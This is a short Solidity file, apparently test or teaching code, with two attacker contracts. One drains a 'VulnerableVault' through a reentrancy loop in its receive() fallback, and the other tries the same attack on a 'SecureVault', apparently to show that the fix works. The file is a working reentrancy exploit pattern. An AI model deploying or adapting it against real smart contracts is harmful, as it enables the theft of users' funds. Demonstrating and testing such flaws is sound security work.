// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {VulnerableVault, SecureVault} from "../src/Vault.sol";

    
contract ReentrancyAttacker {
    VulnerableVault public target;
    uint256 public attackAmount;

    constructor(address _target) {
        target = VulnerableVault(_target);
    }

    function attack() external payable {
        attackAmount = msg.value;
        target.deposit{value: attackAmount}();
        target.withdraw(attackAmount);
    }

    receive() external payable {
        if (address(target).balance >= attackAmount) {
            target.withdraw(attackAmount);
        }
    }

    function stolenBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

contract SecureAttacker {
    SecureVault public target;
    uint256 public attackAmount;

    constructor(address _target) {
        target = SecureVault(_target);
    }

    function attack() external payable {
        attackAmount = msg.value;
        target.deposit{value: attackAmount}();
        target.withdraw(attackAmount);
    }

    receive() external payable {
        if (address(target).balance >= attackAmount) {
            target.withdraw(attackAmount); 
        }
    }
}
    